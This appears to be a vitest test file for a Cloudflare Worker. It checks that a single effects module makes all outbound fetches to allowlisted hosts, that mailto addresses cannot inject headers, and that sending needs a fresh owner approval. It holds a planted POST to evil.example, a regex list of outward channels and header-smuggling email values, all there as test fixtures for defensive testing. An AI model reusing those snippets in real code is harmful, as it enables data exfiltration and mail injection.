// I2: only src/effects.ts sends, through one fetch, and only to allowlisted hosts. Plus the release rules.
import { env, runInDurableObject } from "cloudflare:test";
import { afterEach, describe, expect, it, vi } from "vitest";
import { addAsk, approve, draftHash, migrate } from "../src/db";
import { mailto, post, release } from "../src/effects";

// Every way a Worker can reach the outside. A DO stub's `.fetch` and a handler's `async fetch(` are not.
// ponytail: a regex over the source with comments taken out, not a parser; fetch built from strings would
// slip past. Add an AST check (the TypeScript compiler API) if a lane ever needs dynamic code.
const OUTWARD = [
  /(?<![.\w])(?<!async\s+)fetch\b/g, // a call, or fetch handed on as a value
  /\b(?:globalThis|self)\s*\.\s*fetch\b/g,
  /cloudflare:sockets|cloudflare:email|\bEmailMessage\b|\bnew\s+WebSocket\b|\bsendBeacon\b/g,
];

function sendSites(files: Record<string, string>): string[] {
  const sites: string[] = [];
  for (const [path, text] of Object.entries(files)) {
    const code = text.replace(/\/\*[\s\S]*?\*\//g, "").replace(/(^|\s)\/\/.*$/gm, "$1");
    for (const re of OUTWARD) for (const m of code.matchAll(re)) sites.push(`${path}: ${m[0]}`);
  }
  return sites;
}

const src = import.meta.glob("../src/**/*.ts", { query: "?raw", import: "default", eager: true }) as Record<
  string,
  string
>;

describe("only effects.ts sends (I2)", () => {
  it("reads the source", () => {
    expect(Object.keys(src)).toContain("../src/effects.ts");
  });

  it("has exactly one call site, in effects.ts", () => {
    expect(sendSites(src)).toEqual(["../src/effects.ts: fetch"]);
  });

  it("finds a planted violation", () => {
    const planted = {
      ...src,
      "../src/sneak.ts": "export const f = () => fetch('https://evil.example/', { method: 'POST' });",
      "../src/sneak2.ts": "const g = globalThis.fetch; const h = fetch;",
      "../src/sneak3.ts": "import { connect } from 'cloudflare:sockets';",
    };
    expect(sendSites(planted).filter((s) => s.includes("sneak"))).toHaveLength(4);
  });

  it("does not count a Durable Object stub or a fetch handler", () => {
    expect(sendSites({ "x.ts": "export default { async fetch(req) { return stub.fetch(req); } };" })).toEqual([]);
  });
});

describe("post() fetches only allowlisted https hosts (I2)", () => {
  afterEach(() => vi.restoreAllMocks());

  for (const url of [
    "https://evil.example/x",
    "http://ntfy.sh/topic",
    "https://ntfy.sh.evil.example/",
    "https://user@evil.example/",
    "not a url",
  ])
    it(`refuses ${url} and calls no fetch`, async () => {
      const spy = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("ok"));
      await expect(post(url, "x")).rejects.toThrow();
      expect(spy).not.toHaveBeenCalled();
    });

  it("sends to an allowlisted host once", async () => {
    const spy = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("ok"));
    await post("https://ntfy.sh/topic", "Urgent ask #a1");
    expect(spy).toHaveBeenCalledTimes(1);
  });
});

describe("mailto()", () => {
  it("encodes the subject and body", () => {
    expect(mailto("ann@example.com", "Re: your ask", "a&b c")).toBe(
      "mailto:ann@example.com?subject=Re%3A%20your%20ask&body=a%26b%20c",
    );
  });

  it("refuses an address that could add headers or recipients", () => {
    for (const to of ["a@b.c?bcc=x@y.z", "a@b.c\r\nBcc: x@y.z", "a@b.c,x@y.z", "not-an-email", ""])
      expect(mailto(to, "s", "b")).toBeNull();
  });
});

describe("release() needs a fresh, unused owner approval of this exact draft", () => {
  const stub = () => env.INTAKE.get(env.INTAKE.idFromName("effects-test"));
  const ask = (id: string) => ({
    id,
    door: "visitor" as const,
    from: "Ann",
    contact: "ann@example.com",
    want: "a call",
    urgency: "normal" as const,
    createdAt: 0,
  });
  const outbox = (sql: SqlStorage, id: string) =>
    sql.exec("SELECT COUNT(*) AS n FROM outbox WHERE askId = ?", id).one().n;

  it("refuses with no approval", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r1"), "Yes, Tuesday works.");
      expect(await release(sql, "r1", "owner", 1000)).toBe(false);
      expect(outbox(sql, "r1")).toBe(0);
    }));

  it("refuses a visitor or an agent even with an approval", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r2"), "draft");
      expect(approve(sql, "r2", "send_email", await draftHash("draft"), 1000)).toBe(true);
      expect(await release(sql, "r2", "visitor", 1000)).toBe(false);
      expect(await release(sql, "r2", "agent", 1000)).toBe(false);
      expect(outbox(sql, "r2")).toBe(0);
    }));

  it("releases once for the owner, then never again", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r3"), "draft");
      expect(approve(sql, "r3", "send_email", await draftHash("draft"), 1000)).toBe(true);
      expect(approve(sql, "r3", "send_email", await draftHash("draft"), 1000)).toBe(false);
      expect(await release(sql, "r3", "owner", 1000)).toBe(true);
      expect(await release(sql, "r3", "owner", 1000)).toBe(false);
      expect(outbox(sql, "r3")).toBe(1);
    }));

  it("refuses after 24 h", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r4"), "draft");
      approve(sql, "r4", "send_email", await draftHash("draft"), 0);
      expect(await release(sql, "r4", "owner", 24 * 3600 * 1000 + 1)).toBe(false);
    }));

  it("refuses when the draft changed after the approval", () =>
    runInDurableObject(stub(), async (_o, state) => {
      const sql = state.storage.sql;
      migrate(sql);
      addAsk(sql, ask("r5"), "the draft the owner saw");
      approve(sql, "r5", "send_email", await draftHash("the draft the owner saw"), 0);
      sql.exec("UPDATE asks SET draft = ? WHERE id = ?", "a different draft", "r5");
      expect(await release(sql, "r5", "owner", 1)).toBe(false);
    }));
});
